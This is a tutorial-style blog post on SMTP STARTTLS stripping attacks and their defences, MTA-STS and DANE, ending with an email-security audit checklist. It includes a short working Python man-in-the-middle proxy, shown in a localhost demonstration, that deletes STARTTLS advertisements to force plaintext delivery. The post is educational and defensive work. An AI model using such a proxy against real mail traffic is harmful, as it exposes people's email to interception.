## STARTTLS Downgrade Attacks and How MTA-STS and DANE Prevent Them
---

I've been studying mail protocols in depth recently, including working on a tool to audit a domain's email security configuration. The most surprising finding was that when one mail server sends email to another, **encryption is optional by design**, and an attacker in the middle can disable it.

This post covers how email moves between servers, why STARTTLS works the way it does, a local demonstration of stripping it, and the two standards (MTA-STS and DANE) designed to prevent it.


### Background: How Email Gets From A to B
---

When you send an email, it takes several hops:

```
 [ your mail app ]
        |
        |  port 587 (submission), you log in here
        v
 [ your provider's outgoing server ]
        |
        |  "where does mail for victim.com go?"  ->  DNS MX lookup
        |
        |  port 25 (SMTP relay), server to server
        v
 [ victim.com's MX server ]
        |
        |  port 993 (IMAPS) or 995 (POP3S)
        v
 [ recipient's mail app ]
```

The **MX record** in DNS tells the sending server which machines accept mail for a domain:

```
$ dig +short MX gmail.com
5 gmail-smtp-in.l.google.com.
10 alt1.gmail-smtp-in.l.google.com.
20 alt2.gmail-smtp-in.l.google.com.
30 alt3.gmail-smtp-in.l.google.com.
40 alt4.gmail-smtp-in.l.google.com.
```

The lower the number, the higher the priority. The sending server connects to one of those on **port 25** and hands over the message. That server-to-server hop is the focus of this post.

Mail uses a number of ports:

| Port | Protocol | Used for | Encryption |
|---|---|---|---|
| 25 | SMTP | Server to server relay | Optional STARTTLS |
| 587 | Submission | Your app sending through your provider | STARTTLS, usually required |
| 465 | SMTPS | Same as 587 | TLS from the first byte |
| 143 / 993 | IMAP / IMAPS | Reading mail | STARTTLS / TLS from the first byte |
| 110 / 995 | POP3 / POP3S | Reading mail | STARTTLS / TLS from the first byte |


### Background: What STARTTLS Is
---

SMTP dates from 1982, when encryption was not a design consideration. Rather than replacing it, encryption was added in 1999 with an extension called **STARTTLS** (the current spec is RFC 3207). The process:

1. Connect in **plaintext**.
2. Send `EHLO`. The server replies with a list of features it supports. If `STARTTLS` is in the list, encryption is available.
3. Send `STARTTLS`. Both sides do a TLS handshake **on the same connection**.
4. Start over with a fresh `EHLO`, now inside the encrypted tunnel.

This can be observed manually. Here is a session with Gmail's submission server on port 587 using `nc`:

```
$ nc smtp.gmail.com 587
220 smtp.gmail.com ESMTP 6a1803df08f44-92455fd410csm23496306d6.24 - gsmtp
EHLO test.local
250-smtp.gmail.com at your service, [REDACTED]
250-SIZE 35882577
250-8BITMIME
250-STARTTLS
250-ENHANCEDSTATUSCODES
250-PIPELINING
250-CHUNKING
250-SMTPUTF8
250 LIMITS MAILMAX=1000 RCPTMAX=100
QUIT
221 2.0.0 closing connection 6a1803df08f44-92455fd410csm23496306d6.24 - gsmtp
```

The `250-STARTTLS` line is present. Here is the same exchange with `openssl` handling the STARTTLS upgrade:

```
$ openssl s_client -starttls smtp -connect smtp.gmail.com:587 -crlf -quiet
...
EHLO test.local
250-smtp.gmail.com at your service, [REDACTED]
250-SIZE 35882577
250-8BITMIME
250-AUTH LOGIN PLAIN XOAUTH2 PLAIN-CLIENTTOKEN OAUTHBEARER XOAUTH
250-ENHANCEDSTATUSCODES
250-PIPELINING
250-CHUNKING
250-SMTPUTF8
250 LIMITS MAILMAX=1000 RCPTMAX=100
```

Two things changed. `STARTTLS` is no longer listed (the session is already encrypted), and an `AUTH` line now appears. Gmail does not **offer** authentication until the connection is encrypted. That is how a well configured server should behave, and it is one of the first things I check: does the server advertise `AUTH PLAIN` or `AUTH LOGIN` before STARTTLS?

`openssl s_client -starttls` also works for `imap`, `pop3`, `ftp`, `ldap`, and a few others, which makes it useful for checking certs and TLS versions on any of these services.


### The Problem: Opportunistic TLS
---

On port 587, a mail client **knows** the provider supports TLS, so it can refuse to continue without it. Server-to-server delivery on port 25 is different.

There are millions of mail servers, and many of them don't support TLS, or have an expired or self-signed cert. If sending servers refused to deliver to them, a large amount of email would fail. So the convention became **opportunistic TLS**:

> If the receiving server offers STARTTLS, use it. If it doesn't, send the message in plaintext. Certificate validation is optional.

That protects against passive eavesdropping, which is an improvement. But look at step 2 again. The `250-STARTTLS` advertisement is sent **before** encryption starts, in plaintext, with no way to verify it wasn't tampered with.

So anyone positioned in the middle of the connection (a malicious network, a compromised router, or an untrustworthy ISP) can **delete the STARTTLS line**. The sending server concludes that the receiver doesn't support encryption and sends everything in plaintext. That's a **STARTTLS stripping** (or downgrade) attack.

This is not theoretical. In 2014 the EFF reported ISPs in the US and Thailand stripping STARTTLS from their customers' SMTP traffic. And for years, Cisco firewalls with SMTP inspection turned on would rewrite `STARTTLS` into `XXXXXXXX`, which silently disabled encryption for everything behind them.


### Demonstration: Stripping STARTTLS Locally
---

To demonstrate this, I built three small Python components on localhost:

1. **A fake receiving server** on port 2525 that advertises STARTTLS like a normal mail server
2. **A "man in the middle" proxy** on port 2526 that forwards everything but drops any line containing STARTTLS
3. **A sending server** that behaves opportunistically: uses STARTTLS if offered, otherwise sends in plaintext

The proxy is the key component, and it is short:

```python
async def pipe(src, dst, label, strip=False):
    while line := await src.readline():
        if strip and b"STARTTLS" in line.upper():
            print(f"[proxy] dropped: {line.decode().strip()}")
            continue
        print(f"[{label}] {line.decode().rstrip()}")
        dst.write(line)
        await dst.drain()
    dst.close()


async def handle(c_reader, c_writer):
    s_reader, s_writer = await asyncio.open_connection("127.0.0.1", 2525)
    await asyncio.gather(
        pipe(c_reader, s_writer, "client"),
        pipe(s_reader, c_writer, "server", strip=True),
    )
```

The sender behaves the way most real mail servers do:

```python
s = smtplib.SMTP("127.0.0.1", port)
s.ehlo("mail.sender.lab")
if s.has_extn("starttls"):
    print("server offers STARTTLS, upgrading")
    # s.starttls() would go here
else:
    print("no STARTTLS offered, sending in plaintext anyway")
s.sendmail("ceo@sender.lab", "finance@victim.lab",
           "Subject: wire details\r\n\r\nNew account number is 1234-5678\r\n")
```

Sending directly to the server, then through the proxy:

```
$ python3 sender.py 2525
server offers STARTTLS, upgrading

$ python3 sender.py 2526
no STARTTLS offered, sending in plaintext anyway
```

The proxy log:

```
[server] 220 mx.victim.lab ESMTP
[client] ehlo mail.sender.lab
[server] 250-mx.victim.lab
[server] 250-PIPELINING
[proxy] dropped: 250-STARTTLS
[server] 250 8BITMIME
[client] mail FROM:<ceo@sender.lab>
[server] 250 2.1.0 ok
[client] rcpt TO:<finance@victim.lab>
[server] 250 2.1.0 ok
[client] data
[server] 354 go ahead
[client] Subject: wire details
[client] 
[client] New account number is 1234-5678
[client] .
[server] 250 2.0.0 queued
[client] quit
[server] 221 bye
```

Removing a single line caused the entire email, including the body, to pass through the attacker's proxy in plaintext. Neither side detected a problem. The sender didn't log an error and the receiver accepted the message normally.

STARTTLS implementations have had other vulnerabilities as well. A well-known example, CVE-2011-0411 in Postfix, allowed an attacker to inject plaintext commands immediately after `STARTTLS` and have them executed inside the encrypted session. A 2021 research paper called "NO STARTTLS" found more than 40 similar issues across email clients and servers.


### MTA-STS
---

The core problem is that the sending server has no trusted way to know "this domain **always** supports TLS, so if it suddenly doesn't, something is wrong". **MTA-STS** (RFC 8461, from 2018) solves that by publishing a policy over HTTPS, which is protected by normal web certificates.

It has two parts. A DNS TXT record that says "I have a policy" (and a version ID that changes whenever the policy changes):

```
$ dig +short TXT _mta-sts.gmail.com
"v=STSv1; id=20190429T010101;"
```

And the policy itself, served from a fixed HTTPS URL:

```
$ curl -s https://mta-sts.gmail.com/.well-known/mta-sts.txt
version: STSv1
mode: enforce
mx: smtp.google.com
mx: gmail-smtp-in.l.google.com
mx: *.gmail-smtp-in.l.google.com
max_age: 86400
```

What each line means:

- `mode: enforce` means senders **must** use TLS with a valid certificate, or not deliver at all. (`testing` means report problems but deliver anyway, `none` means turn the policy off.)
- `mx:` lines list which mail servers are allowed. The certificate has to match one of these. This also stops an attacker from pointing you at their own server with a spoofed MX record.
- `max_age` is how long senders should cache the policy, in seconds. Gmail uses 86400, which is one day.

So a sending server that supports MTA-STS fetches the policy over HTTPS, caches it, and from then on refuses to fall back to plaintext for that domain. The stripping proxy would cause delivery to fail rather than expose the email.

**The limitation** is that it relies on trust on first use. If an attacker can block the very first policy fetch (or block it after the cache expires), the sender doesn't know a policy exists and falls back to the old opportunistic behaviour. That's why longer `max_age` values (a week or more) are usually recommended.

There's also a companion standard called **TLS-RPT** (RFC 8460) that tells senders where to send reports when TLS fails, so domain owners learn about failures:

```
$ dig +short TXT _smtp._tls.gmail.com
"v=TLSRPTv1;rua=mailto:sts-reports@google.com"
```


### DANE
---

The other approach is **DANE** for SMTP (RFC 7672). Instead of an HTTPS policy, the domain publishes the expected certificate fingerprint in a **TLSA** record in DNS, and the whole zone is signed with **DNSSEC** so it can't be forged.

Posteo, a German mail provider, publishes these records:

```
$ dig +multiline TLSA _25._tcp.mx01.posteo.de
...
;; flags: qr rd ra ad; QUERY: 1, ANSWER: 6, AUTHORITY: 0, ADDITIONAL: 1
...

_25._tcp.mx01.posteo.de. 900 IN	TLSA 3 1 1 (
				0BECB1AF349FC7C52D47BD380303BFAB79EC3D7F32A8
				08843D43FF67270CC419 )
_25._tcp.mx01.posteo.de. 900 IN	TLSA 3 1 1 (
				13815B2C03F7BD63C54869706428442EDAB706D5B018
				A27575CA989129A196D5 )
...
```

The name `_25._tcp.mx01.posteo.de` means "the TLS service on TCP port 25 of this host". `3 1 1` means "this is the server's own certificate (3), match on its public key (1), using a SHA-256 hash (1)". The `ad` flag in the response means my resolver validated the DNSSEC signatures, so the answer is authentic.

Because the expected key is published in signed DNS, there is no trust on first use problem. A sending server that supports DANE knows **before connecting** that it must get TLS with exactly that key. The downside is that DNSSEC has to be set up correctly on the receiving domain, and the sender has to validate it, which much of the internet still doesn't do. That is why large providers have mostly adopted MTA-STS, while DANE is more popular with smaller and European providers.


### Assessment Checklist
---

This is the checklist I use, and the basis for the tool I'm building:

1. **List the MX records** and test each one, not just the first. Backup MX servers are often overlooked and less hardened.
2. **Does each MX offer STARTTLS?** Is the cert valid, unexpired, and does it match the hostname?
3. **Which TLS versions and ciphers?** `openssl s_client -starttls smtp -connect mx:25` for a quick look, `testssl.sh --starttls smtp mx:25` for the full picture.
4. **Is AUTH offered before STARTTLS?** On anything that takes logins (587, 143, 110), it shouldn't be.
5. **Is there an MTA-STS policy?** Is the mode `enforce` or still in `testing`? Do the `mx:` lines actually match the real MX records? A policy that lists an old mail server is a common mistake.
6. **Is TLS-RPT set up** so the domain owner actually hears about failures?
7. **Is DANE published**, and does the TLSA hash match the cert the server actually presents?


### Summary
---

- Server-to-server email (port 25) uses opportunistic STARTTLS: encrypt if you can, plaintext if you can't.
- The STARTTLS advertisement is sent in plaintext, so a man in the middle can delete it and force a downgrade.
- In the local demonstration, removing one line caused the full email to be sent in plaintext with no errors.
- On ports that take logins, a good server won't offer AUTH until after STARTTLS.
- **MTA-STS** publishes an HTTPS policy that says "always use TLS with a valid cert from these MX hosts". Limitation: trust on first use.
- **DANE** puts the expected certificate key in DNSSEC-signed DNS. Stronger, but needs DNSSEC on both ends.
- Publish a TLS-RPT record to receive reports when TLS delivery fails.

Transport security is only one part of email security. SPF, DKIM, and DMARC address sender authentication, which is the other half of the picture.
